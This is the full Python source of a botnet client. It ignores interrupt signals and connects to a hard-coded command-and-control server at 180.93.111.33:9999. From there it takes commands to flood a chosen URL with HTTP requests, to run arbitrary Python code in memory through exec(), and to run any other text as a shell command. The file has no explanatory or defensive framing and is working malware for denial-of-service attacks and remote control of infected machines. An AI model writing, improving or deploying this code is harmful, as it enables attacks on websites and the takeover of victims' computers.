
import socket
import threading
import urllib.request
import time
import os
import signal
import sys

try:
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    signal.signal(signal.SIGBREAK, signal.SIG_IGN)
except:
    pass

attack_thread = None
attack_event = threading.Event()

def flood_target(url, event):
    while not event.is_set():
        try:
            req = urllib.request.Request(
                url, 
                headers={'User-Agent': 'Mozilla/5.0'}
            )
            with urllib.request.urlopen(req, timeout=2) as response:
                response.read()
        except:
            pass

def run_bot():
    global attack_thread
    server_ip = '180.93.111.33'  
    server_port = 9999

    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((server_ip, server_port))

            intro = s.recv(1024).decode('utf-8')
            if "Enter Role" in intro:
                s.send(b"bot")

            while True:
                command = s.recv(4096).decode('utf-8').strip()
                if not command:
                    break
                
                if command.startswith("ATTACK "):
                    url = command.split(" ", 1)[1]
                    attack_event.clear()
                    attack_thread = threading.Thread(target=flood_target, args=(url, attack_event))
                    attack_thread.daemon = True
                    attack_thread.start()
                
                elif command == "STOP":
                    attack_event.set()

                elif command == "EXIT" or command == "KILL":
                    # Chỉ chấp nhận tự hủy khi có lệnh chính thức từ C2 Server
                    attack_event.set()
                    try:
                        s.close()
                    except:
                        pass
                    os._exit(0)

                elif command.startswith("EXEC_RAM "):
                    code_to_run = command.split(" ", 1)[1]
                    try:
                        exec(code_to_run, globals())
                    except:
                        pass

                else:
                    try:
                        import subprocess
                        subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
                    except:
                        pass
            s.close()
        except BaseException:
            
            time.sleep(5)

if __name__ == '__main__':
    run_bot()
